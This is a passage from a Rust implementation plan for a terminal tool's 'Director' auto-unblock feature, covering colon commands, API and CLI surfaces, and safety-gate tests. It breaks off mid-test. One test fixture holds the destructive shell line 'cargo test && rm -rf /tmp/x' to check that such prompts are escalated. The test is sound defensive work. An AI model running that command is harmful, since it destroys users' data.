git add src/ui/director_views.rs src/ui/director_console.rs src/ui/oia.rs
git commit -m "feat(ui): add Director Rules/History console tabs and Auto counter badge"
```

---

### Task 6: `:director` Colon Commands, Palette & Help Catalog *(Wave 3 — parallel with Tasks 5 & 7)*

**Files:**
- Modify: `src/colon_command/parse_director.rs`
- Modify: `src/colon_command/execute_director.rs`
- Modify: `src/ui/help_catalog.rs` (add palette entries to `PALETTE_CATALOG`)
- Modify: `src/ui/help_catalog_data.rs` (add help lines to `HELP_LINES`)

**Interfaces:**
- Consumes: Task 4 (`DirectorOp::{PolicyShow, AutoPause, AutoResume, History, RulesList, RulesCandidates, RuleApprove, RuleReject, AutoEvaluate}`), Task 1 (`RuleDecision::parse_str`)
- Produces:
  - Colon grammar:
    - `:director policy` / `:director policy show` -> `DirectorOp::PolicyShow`
    - `:director policy pause` / `:director auto pause` -> `DirectorOp::AutoPause`
    - `:director policy resume` / `:director auto resume` -> `DirectorOp::AutoResume`
    - `:director auto eval` -> `DirectorOp::AutoEvaluate`
    - `:director history [--auto] [--limit <N>]` -> `DirectorOp::History { auto_only, limit }`
    - `:director rules` / `:director rules list` -> `DirectorOp::RulesList`
    - `:director rules candidates` -> `DirectorOp::RulesCandidates`
    - `:director rules approve <rule_id> [allow|deny|ask]` -> `DirectorOp::RuleApprove { rule_id, decision }`
    - `:director rules reject <rule_id>` -> `DirectorOp::RuleReject { rule_id }`

- [ ] **Step 1: Write failing parser tests in `src/colon_command/parse_director.rs`**

```rust
#[cfg(test)]
mod learning_parse_tests {
    use super::*;
    use crate::action::Action;
    use crate::config::director::RuleDecision;
    use crate::wm::director::DirectorOp;

    #[test]
    fn parses_director_policy_history_and_rules_commands() {
        assert_eq!(parse_director_args(&["policy"]).unwrap(), Action::Director(DirectorOp::PolicyShow));
        assert_eq!(parse_director_args(&["policy", "pause"]).unwrap(), Action::Director(DirectorOp::AutoPause));
        assert_eq!(parse_director_args(&["auto", "pause"]).unwrap(), Action::Director(DirectorOp::AutoPause));
        assert_eq!(parse_director_args(&["auto", "resume"]).unwrap(), Action::Director(DirectorOp::AutoResume));
        assert_eq!(
            parse_director_args(&["history", "--auto", "--limit", "25"]).unwrap(),
            Action::Director(DirectorOp::History { auto_only: true, limit: 25 })
        );
        assert_eq!(parse_director_args(&["rules"]).unwrap(), Action::Director(DirectorOp::RulesList));
        assert_eq!(parse_director_args(&["rules", "candidates"]).unwrap(), Action::Director(DirectorOp::RulesCandidates));
        assert_eq!(
            parse_director_args(&["rules", "approve", "rule-abc", "allow"]).unwrap(),
            Action::Director(DirectorOp::RuleApprove {
                rule_id: "rule-abc".to_string(),
                decision: RuleDecision::Allow,
            })
        );
        assert_eq!(
            parse_director_args(&["rules", "reject", "rule-abc"]).unwrap(),
            Action::Director(DirectorOp::RuleReject { rule_id: "rule-abc".to_string() })
        );
        assert!(parse_director_args(&["history", "--limit", "notanumber"]).is_err());
    }
}
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cargo test -q --lib colon_command::parse_director::learning_parse_tests`
Expected: FAIL (`unknown director subcommand`).

- [ ] **Step 3: Implement parser, executor arms, palette entries, and help lines**

In `src/wm/director/mod.rs`, add `pub use learning_types::{AutoBlockReason, DecisionEvent, LearnedRule, PolicyDecision, Precedent};` alongside the module declarations and `DirectorOp` additions.

In `src/colon_command/parse_director.rs`, call `if let Some(res) = parse_learning_director_args(args) { return res; }` at the top of `parse_director_args`.

Add to `src/colon_command/parse_director.rs`:
```rust
pub(crate) fn parse_learning_director_args(args: &[&str]) -> Option<Result<Action, String>> {
    let op = match args {
        ["policy"] | ["policy", "show"] => DirectorOp::PolicyShow,
        ["policy", "pause"] | ["auto", "pause"] => DirectorOp::AutoPause,
        ["policy", "resume"] | ["auto", "resume"] => DirectorOp::AutoResume,
        ["auto", "eval"] => DirectorOp::AutoEvaluate,
        ["rules"] | ["rules", "list"] => DirectorOp::RulesList,
        ["rules", "candidates"] => DirectorOp::RulesCandidates,
        ["rules", "approve", rule_id] => DirectorOp::RuleApprove {
            rule_id: (*rule_id).to_string(),
            decision: RuleDecision::Allow,
        },
        ["rules", "approve", rule_id, dec] => match RuleDecision::parse_str(dec) {
            Ok(decision) => DirectorOp::RuleApprove {
                rule_id: (*rule_id).to_string(),
                decision,
            },
            Err(e) => return Some(Err(e)),
        },
        ["rules", "reject", rule_id] => DirectorOp::RuleReject {
            rule_id: (*rule_id).to_string(),
        },
        ["history", rest @ ..] => {
            let mut auto_only = false;
            let mut limit = 50usize;
            let mut i = 0;
            while i < rest.len() {
                match rest[i] {
                    "--auto" => {
                        auto_only = true;
                        i += 1;
                    }
                    "--limit" => {
                        let Some(raw) = rest.get(i + 1) else {
                            return Some(Err("Usage: :director history [--auto] [--limit <N>]".to_string()));
                        };
                        match raw.parse::<usize>() {
                            Ok(n) => limit = n.clamp(1, 1000),
                            Err(_) => return Some(Err(format!("invalid --limit '{raw}'"))),
                        }
                        i += 2;
                    }
                    other => return Some(Err(format!("unknown history flag '{other}'"))),
                }
            }
            DirectorOp::History { auto_only, limit }
        }
        _ => return None,
    };
    Some(Ok(Action::Director(op)))
}
```

Add matching arms in `src/colon_command/execute_director.rs`:
```rust
        DirectorOp::PolicyShow => {
            let json = wm.director().policy_summary_json(&wm.config().director);
            wm.set_command_data(json.to_json_string());
            let status = format!(
                "Director policy: mode={} paused={} auto={}",
                wm.config().director.auto_approve.as_str(),
                wm.director().is_auto_paused(),
                wm.director().auto_count()
            );
            wm.active_pane_mut().set_status_message(Some(status));
        }
        DirectorOp::AutoPause => {
            wm.director_mut().set_auto_paused(true);
            wm.set_command_data(wm.director().policy_summary_json(&wm.config().director).to_json_string());
            wm.active_pane_mut().set_status_message(Some("Director auto-unblock PAUSED".to_string()));
        }
        DirectorOp::AutoResume => {
            wm.director_mut().set_auto_paused(false);
            wm.set_command_data(wm.director().policy_summary_json(&wm.config().director).to_json_string());
            wm.active_pane_mut().set_status_message(Some("Director auto-unblock RESUMED".to_string()));
        }
        DirectorOp::History { auto_only, limit } => {
            let json = wm.director().history_json(auto_only, limit);
            wm.set_command_data(json.to_json_string());
            let count = wm.director().recent_history(auto_only, limit).len();
            wm.active_pane_mut().set_status_message(Some(format!(
                "Director history: {count} entries (auto_only={auto_only})"
            )));
        }
        DirectorOp::RulesList => {
            let json = wm.director().rules_json(false);
            wm.set_command_data(json.to_json_string());
            let count = wm.director().all_rules().len();
            wm.active_pane_mut().set_status_message(Some(format!("Director rules: {count} total")));
        }
        DirectorOp::RulesCandidates => {
            let json = wm.director().rules_json(true);
            wm.set_command_data(json.to_json_string());
            let count = wm.director().candidate_rules().len();
            wm.active_pane_mut().set_status_message(Some(format!("Director rules: {count} candidates")));
        }
        DirectorOp::RuleApprove { rule_id, decision } => match wm.director_mut().approve_rule(&rule_id, decision) {
            Ok(rule) => {
                wm.active_pane_mut().set_status_message(Some(format!(
                    "Approved rule {} ({})",
                    rule.id,
                    decision.as_str()
                )));
            }
            Err(e) => {
                wm.record_automation_error(e.clone());
                wm.active_pane_mut().set_status_message(Some(e));
            }
        },
        DirectorOp::RuleReject { rule_id } => match wm.director_mut().reject_rule(&rule_id) {
            Ok(rule) => {
                wm.active_pane_mut().set_status_message(Some(format!("Rejected rule {}", rule.id)));
            }
            Err(e) => {
                wm.record_automation_error(e.clone());
                wm.active_pane_mut().set_status_message(Some(e));
            }
        },
        DirectorOp::AutoEvaluate => {
            let cfg = wm.config().director.clone();
            let host_ptys = wm.is_host();
            let targets = wm.director().all_target_keys();
            let mut allowed = 0usize;
            for key in targets {
                if let Some(hash) = wm.director().snapshot(&key).map(|s| s.prompt_hash) {
                    let (verdict, _ev) = wm.director_mut().evaluate_auto_unblock(&key, None, hash, host_ptys, &cfg);
                    if matches!(verdict, crate::wm::director::learning_types::PolicyDecision::Allow { .. }) {
                        allowed += 1;
                    }
                }
            }
            wm.active_pane_mut().set_status_message(Some(format!(
                "Director auto eval: {allowed} allowed"
            )));
        }
```

Add to `PALETTE_CATALOG` (`src/ui/help_catalog.rs`):
```rust
    (":director policy", "—", "Show Director auto-unblock policy mode, pause state, and Auto counter"),
    (":director auto pause", "—", "Globally pause Director auto-unblocking immediately"),
    (":director auto resume", "—", "Resume Director auto-unblocking (local only, non-API)"),
    (":director history --auto", "—", "Inspect recorded Director auto-unblock decisions"),
    (":director rules candidates", "—", "List candidate learned rules ready for approval or rejection"),
```

Add to `HELP_LINES` (`src/ui/help_catalog_data.rs`):
```rust
    (":director policy [show|pause|resume]", "Inspect or globally pause/resume Director auto-unblocking (default off; non-API-writable)"),
    (":director history [--auto] [--limit N]", "Inspect redacted 0600 decisions.jsonl history (--auto filters auto-unblocks)"),
    (":director rules [list|candidates|approve <id> [allow|deny|ask]|reject <id>]", "Review candidate learned rules and approve/reject them"),
```

- [ ] **Step 4: Run tests to verify Task 6 passes**

Run: `cargo test -q --lib colon_command::parse_director`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/colon_command/parse_director.rs src/colon_command/execute_director.rs src/ui/help_catalog.rs src/ui/help_catalog_data.rs
git commit -m "feat(colon): add :director policy/auto/history/rules commands and palette/help entries"
```

---

### Task 7: JSON-RPC, HTTP REST, MCP & CLI Surfaces (`UNI-R01`) *(Wave 3 — parallel with Tasks 5 & 6)*

**Files:**
- Modify: `src/api/rpc_director.rs`
- Modify: `src/api/rpc.rs` (append method names to catalog array near line 190)
- Modify: `src/api/rpc_dispatch.rs:19-21` (add `"director.auto.eval"` to `PTY_REQUIRED_METHODS` and route new methods)
- Modify: `src/api/http_web.rs:83-103` (add `/api/director/*` routes)
- Modify: `src/api/mcp.rs:79-119` (extend `bilterm_director` op dispatch)
- Modify: `src/cli/director_cmd.rs`
- Modify: `src/cli/mod.rs:68-70` (ensure `"auto"` bool flag and `"decision"` value flag exist)

**Interfaces:**
- Consumes: Task 4 (`DirectorOp`, `DirectorState::*_json`), Task 1 (`RuleDecision::parse_str`)
- Produces:
  - JSON-RPC methods: `director.policy`, `director.auto.pause`, `director.auto.resume`, `director.auto.eval`, `director.history`, `director.rules`, `director.rules.approve`, `director.rules.reject`
  - HTTP REST: `GET /api/director/policy`, `POST /api/director/policy/pause`, `POST /api/director/policy/resume`, `GET /api/director/history`, `GET /api/director/rules`
  - MCP `bilterm_director` ops: `policy`, `policy_pause`, `policy_resume`, `auto_eval`, `history`, `rules`, `rules_approve`, `rules_reject`
  - CLI: `bilterm director policy [show|pause|resume]`, `bilterm director history [--auto] [--limit N]`, `bilterm director rules [list|candidates|approve <id> [allow|deny|ask]|reject <id>]`

- [ ] **Step 1: Write failing unit tests in `src/cli/director_cmd.rs` and `src/api/rpc_director.rs`**

```rust
#[cfg(test)]
mod learning_cli_tests {
    use super::*;

    #[test]
    fn parses_director_policy_history_and_rules_cli() {
        let p = parse_director_cli(&["policy".into()]).unwrap();
        assert_eq!(p.method, "director.policy");
        let pause = parse_director_cli(&["policy".into(), "pause".into()]).unwrap();
        assert_eq!(pause.method, "director.auto.pause");
        let hist = parse_director_cli(&["history".into(), "--auto".into(), "--limit".into(), "15".into()]).unwrap();
        assert_eq!(hist.method, "director.history");
        assert_eq!(hist.params.get("auto_only").and_then(JsonValue::as_bool), Some(true));
        assert_eq!(hist.params.get("limit").and_then(JsonValue::as_usize), Some(15));
        let app = parse_director_cli(&["rules".into(), "approve".into(), "rule-1".into(), "allow".into()]).unwrap();
        assert_eq!(app.method, "director.rules.approve");
    }
}
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cargo test -q --lib cli::director_cmd::learning_cli_tests`
Expected: FAIL (`unknown director subcommand`).

- [ ] **Step 3: Implement RPC, HTTP REST, MCP, and CLI handlers**

Add to `src/api/rpc_director.rs`:
```rust
    pub(super) fn dispatch_director_learning(
        &mut self,
        method: &str,
        params: &JsonValue,
    ) -> Option<std::result::Result<JsonValue, String>> {
        let res = match method {
            "director.policy" => Ok(self.wm.director().policy_summary_json(&self.wm.config().director)),
            "director.auto.pause" => {
                self.apply_with_policy(Action::Director(DirectorOp::AutoPause), SnapshotPolicy::Confined)
                    .map(|_| self.wm.director().policy_summary_json(&self.wm.config().director))
            }
            "director.auto.resume" => {
                self.apply_with_policy(Action::Director(DirectorOp::AutoResume), SnapshotPolicy::Confined)
                    .map(|_| self.wm.director().policy_summary_json(&self.wm.config().director))
            }
            "director.history" => {
                let auto_only = params.get("auto_only").and_then(JsonValue::as_bool).unwrap_or(false);
                let limit = params.get("limit").and_then(JsonValue::as_usize).unwrap_or(50).clamp(1, 1000);
                Ok(self.wm.director().history_json(auto_only, limit))
            }
            "director.rules" => {
                let candidates_only = params.get("candidates_only").and_then(JsonValue::as_bool).unwrap_or(false);
                Ok(self.wm.director().rules_json(candidates_only))
            }
            "director.rules.approve" => {
                let Some(rule_id) = params.get("rule_id").and_then(JsonValue::as_str) else {
                    return Some(Err("missing 'rule_id' parameter".to_string()));
                };
                let decision_raw = params.get("decision").and_then(JsonValue::as_str).unwrap_or("allow");
                let decision = match crate::config::director::RuleDecision::parse_str(decision_raw) {
                    Ok(d) => d,
                    Err(e) => return Some(Err(e)),
                };
                self.apply_with_policy(
                    Action::Director(DirectorOp::RuleApprove { rule_id: rule_id.to_string(), decision }),
                    SnapshotPolicy::Confined,
                )
                .map(|_| self.wm.director().rules_json(false))
            }
            "director.rules.reject" => {
                let Some(rule_id) = params.get("rule_id").and_then(JsonValue::as_str) else {
                    return Some(Err("missing 'rule_id' parameter".to_string()));
                };
                self.apply_with_policy(
                    Action::Director(DirectorOp::RuleReject { rule_id: rule_id.to_string() }),
                    SnapshotPolicy::Confined,
                )
                .map(|_| self.wm.director().rules_json(false))
            }
            "director.auto.eval" => {
                let cfg = self.wm.config().director.clone();
                let host_ptys = self.wm.is_host();
                let targets = self.wm.director().all_target_keys();
                let mut results = Vec::new();
                for key in targets {
                    if let Some(hash) = self.wm.director().snapshot(&key).map(|s| s.prompt_hash) {
                        let (verdict, ev) = self.wm.director_mut().evaluate_auto_unblock(&key, None, hash, host_ptys, &cfg);
                        if let Some(event) = ev {
                            self.push_event(event);
                        }
                        let (status, detail) = match verdict {
                            crate::wm::director::learning_types::PolicyDecision::Allow { rule_id, .. } => ("allow", rule_id),
                            crate::wm::director::learning_types::PolicyDecision::Escalate { reason, .. } => ("escalate", reason.code().to_string()),
                        };
                        results.push(JsonValue::obj([
                            ("session", JsonValue::String(key.1)),
                            ("pane_id", JsonValue::Number(key.2 as i64)),
                            ("status", JsonValue::String(status.to_string())),
                            ("detail", JsonValue::String(detail)),
                        ]));
                    }
                }
                Ok(JsonValue::obj([("results", JsonValue::Array(results))]))
            }
            _ => return None,
        };
        Some(res)
    }
```

In `src/api/rpc_dispatch.rs`:
- Append `"director.auto.eval"` to `PTY_REQUIRED_METHODS` (line 20).
- In `dispatch_method`, forward `director.policy | director.auto.* | director.history | director.rules*` to `self.dispatch_director_learning(method, params)`.

In `src/api/rpc.rs`:
- Add `"director.policy"`, `"director.auto.pause"`, `"director.auto.resume"`, `"director.auto.eval"`, `"director.history"`, `"director.rules"`, `"director.rules.approve"`, `"director.rules.reject"` to the method list array.

In `src/api/http_web.rs`:
```rust
        ("GET", ["director", "policy"]) => rpc(tx, "director.policy", JsonValue::obj([] as [(&str, JsonValue); 0])).await,
        ("POST", ["director", "policy", "pause"]) => rpc(tx, "director.auto.pause", JsonValue::obj([] as [(&str, JsonValue); 0])).await,
        ("POST", ["director", "policy", "resume"]) => rpc(tx, "director.auto.resume", JsonValue::obj([] as [(&str, JsonValue); 0])).await,
        ("GET", ["director", "history"]) => {
            let auto_only = query_param(full_path, "auto").is_some_and(|v| v == "1" || v == "true");
            let limit = query_param(full_path, "limit").and_then(|v| v.parse::<i64>().ok()).unwrap_or(50);
            rpc(
                tx,
                "director.history",
                JsonValue::obj([
                    ("auto_only", JsonValue::Bool(auto_only)),
                    ("limit", JsonValue::Number(limit)),
                ]),
            )
            .await
        }
        ("GET", ["director", "rules"]) => {
            let candidates = query_param(full_path, "candidates").is_some_and(|v| v == "1" || v == "true");
            rpc(
                tx,
                "director.rules",
                JsonValue::obj([("candidates_only", JsonValue::Bool(candidates))]),
            )
            .await
        }
```

In `src/api/mcp.rs` inside `director_method(args: &JsonValue)`:
```rust
        "policy" => Some("director.policy"),
        "policy_pause" => Some("director.auto.pause"),
        "policy_resume" => Some("director.auto.resume"),
        "auto_eval" => Some("director.auto.eval"),
        "history" => Some("director.history"),
        "rules" => Some("director.rules"),
        "rules_approve" => Some("director.rules.approve"),
        "rules_reject" => Some("director.rules.reject"),
```

In `src/cli/director_cmd.rs`, call `if let Some(res) = parse_learning_subcommand(args) { return res; }` at the top of `parse_director_cli`.

Add to `src/cli/director_cmd.rs`:
```rust
pub fn parse_learning_subcommand(args: &[String]) -> Option<Result<RpcCall, String>> {
    let first = args.first().map(String::as_str)?;
    let parsed = match split_args(&args[1..]) {
        Ok(p) => p,
        Err(e) => return Some(Err(e)),
    };
    let call = match (first, parsed.pos.first().map(String::as_str)) {
        ("policy", None | Some("show")) => RpcCall {
            method: "director.policy".to_string(),
            params: JsonValue::obj([] as [(&str, JsonValue); 0]),
            poll: None,
        },
        ("policy", Some("pause")) | ("auto", Some("pause")) => RpcCall {
            method: "director.auto.pause".to_string(),
            params: JsonValue::obj([] as [(&str, JsonValue); 0]),
            poll: None,
        },
        ("policy", Some("resume")) | ("auto", Some("resume")) => RpcCall {
            method: "director.auto.resume".to_string(),
            params: JsonValue::obj([] as [(&str, JsonValue); 0]),
            poll: None,
        },
        ("history", _) => {
            let auto_only = parsed.flags.contains_key("auto");
            let limit = match parsed.flags.get("limit").and_then(|v| v.as_deref()) {
                Some(raw) => match raw.parse::<i64>() {
                    Ok(n) => n,
                    Err(_) => return Some(Err(format!("invalid --limit '{raw}'"))),
                },
                None => 50,
            };
            RpcCall {
                method: "director.history".to_string(),
                params: JsonValue::obj([
                    ("auto_only", JsonValue::Bool(auto_only)),
                    ("limit", JsonValue::Number(limit)),
                ]),
                poll: None,
            }
        }
        ("rules", None | Some("list")) => RpcCall {
            method: "director.rules".to_string(),
            params: JsonValue::obj([("candidates_only", JsonValue::Bool(false))]),
            poll: None,
        },
        ("rules", Some("candidates")) => RpcCall {
            method: "director.rules".to_string(),
            params: JsonValue::obj([("candidates_only", JsonValue::Bool(true))]),
            poll: None,
        },
        ("rules", Some("approve")) => {
            let Some(id) = parsed.pos.get(1) else {
                return Some(Err("Usage: bilterm director rules approve <rule_id> [allow|deny|ask]".to_string()));
            };
            let decision = parsed.pos.get(2).map(String::as_str).unwrap_or("allow");
            RpcCall {
                method: "director.rules.approve".to_string(),
                params: JsonValue::obj([
                    ("rule_id", JsonValue::String(id.clone())),
                    ("decision", JsonValue::String(decision.to_string())),
                ]),
                poll: None,
            }
        }
        ("rules", Some("reject")) => {
            let Some(id) = parsed.pos.get(1) else {
                return Some(Err("Usage: bilterm director rules reject <rule_id>".to_string()));
            };
            RpcCall {
                method: "director.rules.reject".to_string(),
                params: JsonValue::obj([("rule_id", JsonValue::String(id.clone()))]),
                poll: None,
            }
        }
        _ => return None,
    };
    Some(Ok(call))
}
```
And ensure `"auto"` is in `BOOL_FLAGS` in `src/cli/mod.rs:69`.

- [ ] **Step 4: Run tests to verify Task 7 passes**

Run: `cargo test -q --lib cli::director_cmd api::rpc_director`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/api/rpc_director.rs src/api/rpc.rs src/api/rpc_dispatch.rs src/api/http_web.rs src/api/mcp.rs src/cli/director_cmd.rs src/cli/mod.rs
git commit -m "feat(api): expose director policy/history/rules across RPC, HTTP, MCP, and CLI"
```

---

### Task 8: Hard Safety Gate Integration Suite, `action_tests` Reachability & Verification *(Wave 4)*

**Files:**
- Modify: `src/action_tests.rs:336-385` (add all 9 new `DirectorOp` variants to `every_action_is_reachable_from_keymap_colon_or_rpc`)
- Create: `tests/director_learning.rs`

**Interfaces:**
- Consumes: All interfaces produced by Tasks 1–7.
- Produces: Complete regression suite covering every Spec 4 invariant.

- [ ] **Step 1: Add all new `DirectorOp` variants to `src/action_tests.rs` and write `tests/director_learning.rs`**

Add these samples to `every_action_is_reachable_from_keymap_colon_or_rpc` in `src/action_tests.rs`:

```rust
        Action::Director(DirectorOp::PolicyShow),
        Action::Director(DirectorOp::AutoPause),
        Action::Director(DirectorOp::AutoResume),
        Action::Director(DirectorOp::History { auto_only: true, limit: 20 }),
        Action::Director(DirectorOp::RulesList),
        Action::Director(DirectorOp::RulesCandidates),
        Action::Director(DirectorOp::RuleApprove {
            rule_id: "rule-demo".to_string(),
            decision: crate::config::director::RuleDecision::Allow,
        }),
        Action::Director(DirectorOp::RuleReject { rule_id: "rule-demo".to_string() }),
        Action::Director(DirectorOp::AutoEvaluate),
```

Create `tests/director_learning.rs`:

```rust
//! Integration tests for Spec 4: Decision Learning & Director Auto-Orchestration.

use bilterm::action::Action;
use bilterm::api::{AutomationControlPlane, AutomationEvent, JsonValue};
use bilterm::colon_command::parse_colon_command;
use bilterm::config::director::{AllowlistRule, AutoApproveMode, DirectorConfig, RuleDecision};
use bilterm::wm::director::learner::JOURNAL_MAX_BYTES;
use bilterm::wm::director::learning_types::{compute_prompt_signature, fnv1a_64};
use bilterm::wm::director::{
    AdviceAction, AdviceProposal, AutoBlockReason, BlockerKind, BlockerSnapshot,
    DirectorOp, PolicyDecision, RiskClass,
};

fn snapshot_stub(tool: Option<&str>, kind: BlockerKind, line: &str) -> BlockerSnapshot {
    let prompt_tail = vec![line.to_string()];
    let prompt_hash = fnv1a_64(line.as_bytes());
    BlockerSnapshot {
        origin: "local".to_string(),
        session: "s1".to_string(),
        pane_id: 1,
        pane_key: "local:s1:1".to_string(),
        coords: "D:(1,1,1,1)".to_string(),
        tool_id: tool.map(str::to_string),
        binding_kind: "pinned".to_string(),
        state: "blocked".to_string(),
        blocker_kind: kind,
        password_locked: false,
        read_only: false,
        prompt_tail,
        prompt_hash,
        parsed_choices: Vec::new(),
        blocked_since_ms: 1,
        snoozed_until_ms: None,
        advice: Vec::new(),
    }
}

#[test]
fn non_api_writable_director_config_and_rule_approval() {
    let mut plane = AutomationControlPlane::new_headless(24, 80);
    plane.wm.config_mut().api.allow_config_write = true;

    for key in [
        "director",
        "director.auto_approve",
        "director.allowlist",
        "director.rules",
    ] {
        let denial = plane
            .wm
            .config_write_denied(&Action::ConfigSet(key.to_string(), "\"allowlist\"".to_string()));
        assert!(denial.is_some(), "expected denial for {key}");
    }

    assert!(
        plane
            .wm
            .config_write_denied(&Action::Director(DirectorOp::RuleApprove {
                rule_id: "rule-1".to_string(),
                decision: RuleDecision::Allow,
            }))
            .is_some()
    );
    assert!(
        plane
            .wm
            .config_write_denied(&Action::Director(DirectorOp::AutoResume))
            .is_some()
    );
    assert!(
        plane
            .wm
            .config_write_denied(&Action::Director(DirectorOp::AutoPause))
            .is_none()
    );
}

#[test]
fn no_host_ptys_daemon_refuses_auto_eval_and_policy_returns_off() {
    let mut plane = AutomationControlPlane::new_headless(24, 80);
    let policy_resp = plane.dispatch_method("director.policy", &JsonValue::obj([])).unwrap();
    assert_eq!(policy_resp.get("auto_approve").and_then(JsonValue::as_str), Some("off"));

    let eval_err = plane.dispatch_method("director.auto.eval", &JsonValue::obj([])).unwrap_err();
    assert!(eval_err.contains("no_host_ptys"), "unexpected error: {eval_err}");
}

#[test]
fn hard_safety_gates_block_every_unsafe_case_in_allowlist_and_rule_match() {
    assert_eq!(JOURNAL_MAX_BYTES, 10 * 1024 * 1024);

    for mode in [AutoApproveMode::Allowlist, AutoApproveMode::RuleMatch] {
        let tmp = tempfile::tempdir().unwrap();
        let cfg = DirectorConfig {
            auto_approve: mode,
            auto_min_confidence_bps: 9000,
            allowlist: vec![AllowlistRule {
                id: "al-all".to_string(),
                tool: "grok-build".to_string(),
                blocker_kind: "YesNo".to_string(),
                command_prefix: "cargo test".to_string(),
                cwd_prefix: None,
            }],
            ..DirectorConfig::default()
        };
        let mut plane = AutomationControlPlane::new_headless(24, 80);
        plane.wm.director_mut().attach_journal(tmp.path(), &cfg).unwrap();

        let mut cases = Vec::new();

        let mut echo_lock = snapshot_stub(Some("grok-build"), BlockerKind::YesNo, "cargo test [y/N]");
        echo_lock.password_locked = true;
        cases.push(("echo_lock", echo_lock.prompt_hash, echo_lock, AutoBlockReason::PasswordLocked.code()));

        let mut ro = snapshot_stub(Some("grok-build"), BlockerKind::YesNo, "cargo test [y/N]");
        ro.read_only = true;
        cases.push(("read_only", ro.prompt_hash, ro, AutoBlockReason::ReadOnly.code()));

        let sudo = snapshot_stub(Some("grok-build"), BlockerKind::SudoPassword, "sudo password:");
        cases.push(("sudo", sudo.prompt_hash, sudo, AutoBlockReason::SudoPassword.code()));

        let destructive = snapshot_stub(Some("grok-build"), BlockerKind::YesNo, "cargo test && rm -rf /tmp/x");
        cases.push(("destructive", destructive.prompt_hash, destructive, "destructive_pattern"));

        let unknown = snapshot_stub(None, BlockerKind::YesNo, "cargo test [y/N]");
        cases.push(("unknown_tool", unknown.prompt_hash, unknown, AutoBlockReason::UnknownTool.code()));

        let stale = snapshot_stub(Some("grok-build"), BlockerKind::YesNo, "cargo test [y/N]");
        cases.push(("stale_hash", stale.prompt_hash.wrapping_add(7), stale, AutoBlockReason::PromptHashMismatch.code()));

        for (label, expected_hash, snap, want_code) in cases {
            let key = ("local".to_string(), "s1".to_string(), snap.pane_id);
            plane.wm.director_mut().insert_snapshot(key.clone(), snap);
            let (verdict, ev) = plane.wm.director_mut().evaluate_auto_unblock(&key, None, expected_hash, true, &cfg);
            assert!(ev.is_none(), "{mode:?}/{label} unexpectedly emitted event");
            match verdict {
                PolicyDecision::Escalate { reason, .. } => {
                    assert_eq!(reason.code(), want_code, "{mode:?}/{label}: wrong reason");
                }
                other => panic!("{mode:?}/{label} must escalate, got {other:?}"),
            }
        }
    }

    // RuleMatch also rejects RiskClass::Destructive and RiskClass::Unknown even with approved rule.
    for risk in [RiskClass::Destructive, RiskClass::Unknown] {
        let tmp = tempfile::tempdir().unwrap();
        let cfg = DirectorConfig {
            auto_approve: AutoApproveMode::RuleMatch,
            auto_min_confidence_bps: 9000,
            ..DirectorConfig::default()
        };
        let mut plane = AutomationControlPlane::new_headless(24, 80);
        plane.wm.director_mut().attach_journal(tmp.path(), &cfg).unwrap();

        let mut snap = snapshot_stub(Some("grok-build"), BlockerKind::YesNo, "Allow lint? [y/N]");
        for _ in 0..3 {
            plane.wm.director_mut().record_decision(&snap, None, "choice:1", Some(true), "human:console", 10);
        }
        let cand_id = plane.wm.director().candidate_rules()[0].id.clone();
        plane.wm.director_mut().approve_rule(&cand_id, RuleDecision::Allow).unwrap();
        snap.advice.push(AdviceProposal {
            id: "a-bad".to_string(),
            rank: 1,
            action: AdviceAction::SendChoice("1".to_string()),
            payload: "1".to_string(),
            confidence: 0.99,
            risk_class: risk,
            rationale: "test".to_string(),
            source: "mcp:test".to_string(),
            created_at_ms: 11,
        });
        let key = ("local".to_string(), "s1".to_string(), snap.pane_id);
        let hash = snap.prompt_hash;
        plane.wm.director_mut().insert_snapshot(key.clone(), snap);
        let (verdict, ev) = plane.wm.director_mut().evaluate_auto_unblock(&key, None, hash, true, &cfg);
        assert!(ev.is_none());
        assert!(matches!(verdict, PolicyDecision::Escalate { reason: AutoBlockReason::DisallowedRiskClass, .. }));
    }
}

#[test]
fn global_pause_halts_auto_unblock_and_colon_matches_rpc() {
    let tmp = tempfile::tempdir().unwrap();
    let cfg = DirectorConfig {
        auto_approve: AutoApproveMode::Allowlist,
        allowlist: vec![AllowlistRule {
            id: "al-safe".to_string(),
            tool: "grok-build".to_string(),
            blocker_kind: "YesNo".to_string(),
            command_prefix: "cargo test".to_string(),
            cwd_prefix: None,
        }],
        ..DirectorConfig::default()
    };
    let mut plane = AutomationControlPlane::new_headless(24, 80);
    plane.wm.director_mut().attach_journal(tmp.path(), &cfg).unwrap();

    let mut snap = snapshot_stub(Some("grok-build"), BlockerKind::YesNo, "cargo test [y/N]");
    snap.advice.push(AdviceProposal {
        id: "a1".to_string(),
        rank: 1,
        action: AdviceAction::SendChoice("1".to_string()),
        payload: "1".to_string(),
        confidence: 0.95,
        risk_class: RiskClass::SafeRead,
        rationale: "safe".to_string(),
        source: "mcp:test".to_string(),
        created_at_ms: 1,
    });
    let key = ("local".to_string(), "s1".to_string(), snap.pane_id);
    let hash = snap.prompt_hash;
    plane.wm.director_mut().insert_snapshot(key.clone(), snap);

    let pause_action = parse_colon_command(":director auto pause").unwrap().unwrap();
    plane.wm.apply(pause_action).unwrap();
    let (verdict, ev) = plane.wm.director_mut().evaluate_auto_unblock(&key, None, hash, true, &cfg);
    assert!(ev.is_none());
    assert!(matches!(verdict, PolicyDecision::Escalate { reason: AutoBlockReason::Paused, .. }));

    let resume_action = parse_colon_command(":director auto resume").unwrap().unwrap();
    plane.wm.apply(resume_action).unwrap();
    let (verdict2, ev2) = plane.wm.director_mut().evaluate_auto_unblock(&key, None, hash, true, &cfg);
    assert!(matches!(verdict2, PolicyDecision::Allow { .. }));
    assert!(matches!(ev2, Some(AutomationEvent::DirectorAutoUnblocked { .. })));

    let sig = compute_prompt_signature(&["cargo test [y/N]".to_string()]);
    let hist = plane.dispatch_method(
        "director.history",
        &JsonValue::obj([("auto_only", JsonValue::Bool(true)), ("limit", JsonValue::Number(10))]),
    ).unwrap();
    let arr = hist.get("events").and_then(JsonValue::as_array).unwrap();
    assert_eq!(arr.len(), 1);
    assert_eq!(arr[0].get("prompt_signature").and_then(JsonValue::as_str), Some(sig.as_str()));
}

#[test]
#[cfg(unix)]
fn decisions_jsonl_enforces_0600_and_never_logs_echo_password() {
    use std::os::unix::fs::PermissionsExt;

